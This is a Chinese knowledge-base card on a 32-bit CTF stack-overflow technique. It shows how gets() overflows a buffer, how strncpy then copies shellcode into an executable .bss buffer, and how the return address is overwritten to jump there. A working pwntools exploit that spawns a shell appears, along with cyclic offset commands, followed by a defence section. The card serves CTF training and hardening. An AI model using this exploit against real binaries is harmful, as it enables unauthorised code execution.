---
id: binary-pwn-stack-ret2shellcode-rwx-bss-strncpy-self-copy
title: 32 位 ret2shellcode：借程序自身 strncpy 把 payload 搬进 RWX .bss，再 ret 到 buf2 执行
type: scenario
domain: binary
path: binary/pwn/stack
technique: ret2shellcode-rwx-bss-strncpy-self-copy
aliases:
- ret2shellcode bss
- buf2 RWX 段
- strncpy 搬运 shellcode
- Has RWX segments 利用
- cyclic 偏移 ret2shellcode
tags:
- pwn
- stack-overflow
- ret2shellcode
- bss
- rwx
- strncpy
- gets
- cyclic
- 32bit
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V851
  verified_at: '2026-11-16T08:22:34+08:00'
  notes: 已对照原文与13张图片核对：gets(buf)+strncpy(buf2,buf,100)、.bss buf2=0x804a080、vmmap 0x804a000-0x804b000 rwxp、cyclic 200 崩溃 daab→偏移112、payload shellcode.ljust(112,'A')+p32(buf2) 均与图文一致。ret2text（跳 system('/bin/sh') 分支）与 ret2syscall（pop eax=0xb/pop edx,ecx,ebx/int 0x80，gadgets 0x080bb196/0x0806eb90/0x08049421、binsh 0x80be408）已抽查：dedup 分别判 append_scenario(0.925)/duplicate(0.961)，既有卡 binary-pwn-stack-32bit-gets-ret2win-backdoor、binary-pwn-stack-ret2syscall-32bit 完整覆盖同场景，merge 理由成立。无版本区间；未执行 PoC
---

## 一句话结论

32 位程序中若存在 `gets(buf)` 栈溢出、同时把 `buf` 用 `strncpy(buf2, buf, 100)` 拷进 `.bss` 的全局数组，且该 `.bss` 所在段为可写可执行（checksec 显示 `Has RWX segments`、vmmap 为 `rwxp`），则可在 `buf` 开头放 shellcode、用 `cyclic` 量出偏移 112、把返回地址覆盖为固定的 `buf2` 地址；程序先自行把 shellcode 搬进 RWX 的 `buf2`，`ret` 后直接从 `buf2` 执行，无需栈可执行或 mprotect。

## 原理

- **溢出与自搬运**：`main` 中 `char buf[100]; gets(buf); strncpy(buf2, buf, 100);`。`gets` 无长度限制，可覆盖保存的 EBP 与返回地址；`strncpy` 又把输入的前 100 字节（包含开头的 shellcode）原样复制到 `.bss` 的 `buf2`。
- **为什么能执行**：NX 是按页/段属性生效的。该二进制编译/链接后 `.bss` 所在段没有设置 NX，`vmmap` 显示 `0x804a000-0x804b000 rwxp`，因此写入 `buf2` 的数据可直接作为指令执行；栈是否可执行反而不重要，shellcode 最终执行的位置在 `buf2`。
- **地址固定**：程序未开 PIE 时 `buf2` 的地址（示例 `0x804a080`）固定，不需要泄露；ASLR 只影响栈/库，不影响该 bss 地址。
- **偏移计算**：用 `cyclic 200` 作为输入触发崩溃，崩溃地址中的 4 字节（示例 `0x62616164`，小端对应字符串 `daab`）即覆盖到 EIP 的位置；`cyclic -l daab` 得到偏移 112，即 `buf` 到返回地址的距离。
- **payload 结构**：`shellcode.ljust(112, 'A') + p32(buf2_addr)`。前 100 字节会被 `strncpy` 复制进 `buf2`，shellcode 位于最前面故被完整带入；`ret` 弹出被覆盖的返回地址跳转到 `buf2`，执行 shellcode。
- **与其它 ret2shellcode 的区别**：不依赖栈可执行（`-z execstack`），也不需要在程序里找 `mprotect` 调用或 ROP 链，利用的是链接产物中已存在的 RWX 数据段 + 程序自身的拷贝行为。

## 触发条件

- 32 位 ELF，存在 `gets`/`read` 等栈溢出入口，且能覆盖返回地址。
- 程序中存在把可控缓冲区拷贝到 `.bss`/全局数组的调用（如 `strncpy(buf2, buf, 100)`），拷贝长度覆盖 shellcode。
- 该全局数组所在段可执行：`checksec` 显示 `Has RWX segments`，或 `vmmap`/`/proc/self/maps` 中对应区间为 `rwxp`。
- 二进制未开 PIE（或已泄露 bss 基址），shellcode 地址固定。
- 输入通道能承载二进制 shellcode（`gets`/`read` 可以；命令行参数则需无空字节 shellcode）。

## 利用步骤

1. `checksec ./ret2shellcode`：确认 32 位、无 Canary、无 PIE、`Has RWX segments`（或至少 bss 段可执行）。
2. 反汇编/源码确认：`gets(buf)` 存在溢出；`strncpy(buf2, buf, 100)` 把输入复制到 `.bss` 的 `buf2`，记下 `buf2` 地址。
3. 用 `cyclic 200` 作为输入运行到崩溃，读取 EIP/崩溃地址中的 4 字节，`cyclic -l <4字节>` 得到偏移（示例 112）；注意小端字节序。
4. 用 pwntools `asm(shellcraft.sh())` 生成 shellcode，构造 `shellcode.ljust(112, b'A') + p32(buf2)`。
5. 发送 payload；`strncpy` 后 `main` 返回，`ret` 跳转到 `buf2` 执行 shellcode，进入 shell。

## PoC

```python
from pwn import *

sh = process('./ret2shellcode')
shellcode = asm(shellcraft.sh())
buf2_addr = 0x804a080          # .bss 中 buf2 的地址（按目标二进制确认）

payload = shellcode.ljust(112, b'A') + p32(buf2_addr)
sh.sendline(payload)
sh.interactive()
```

```text
# 偏移测量
pwndbg> cyclic 200            # 作为输入发送后程序崩溃
pwndbg> cyclic -l daab        # 崩溃地址 0x62616164 的小端字符，返回 112
```

说明：地址与偏移来自原文靶场（32 位 `bamboofox-ret2shellcode` 风格题目），不同二进制需重新确认；未在本机执行。

## 变体与关联

- 变体：`.bss` 不可执行时，先用 `mprotect` 把 bss 页改为 RWX 再跳转，见 [binary-pwn-stack-ret2shellcode-mprotect-bss-rwx-page]；或用 ROP `mprotect + read` 写入 shellcode，见 [binary-pwn-rop-mprotect-bss-rwx-read-shellcode]。
- 变体：栈本身可执行时可直接跳到栈上 shellcode（NOP 滑板），见 [binary-pwn-stack-suid-strcpy-ret2shellcode-nop-sled-root]、[binary-pwn-stack-ret2reg-call-eax-stack-shellcode]。
- 关联：有后门函数时的 ret2text 见 [binary-pwn-stack-32bit-gets-ret2win-backdoor]；无 system/shellcode 时的 ret2syscall 见 [binary-pwn-stack-ret2syscall-32bit]。
- 边界：`checksec` 无 `Has RWX segments` 且 bss 段为 `rw-` 时本链失效；`strncpy` 拷贝长度不足以覆盖 shellcode 或会在中间补 `\x00` 时需调整布局。

## 检测与防御

- 编译加固：用 `-z noexecstack`/默认 NX 编译，确保数据段不可执行（W^X）；开启 PIE/ASLR 增加地址不确定性。
- 代码层：禁用 `gets` 等无边界函数，`strncpy` 限制长度并校验来源；把拷贝目标放在不可执行页。
- 检测：二进制 checksec 出现 `Has RWX segments` 即高风险；运行时监控对数据段的执行（NX 违规）、`gets` 调用与异常大输入。
- 出题/审计：避免同时提供「栈溢出 + 可控拷贝到 RWX 全局缓冲区」的组合。
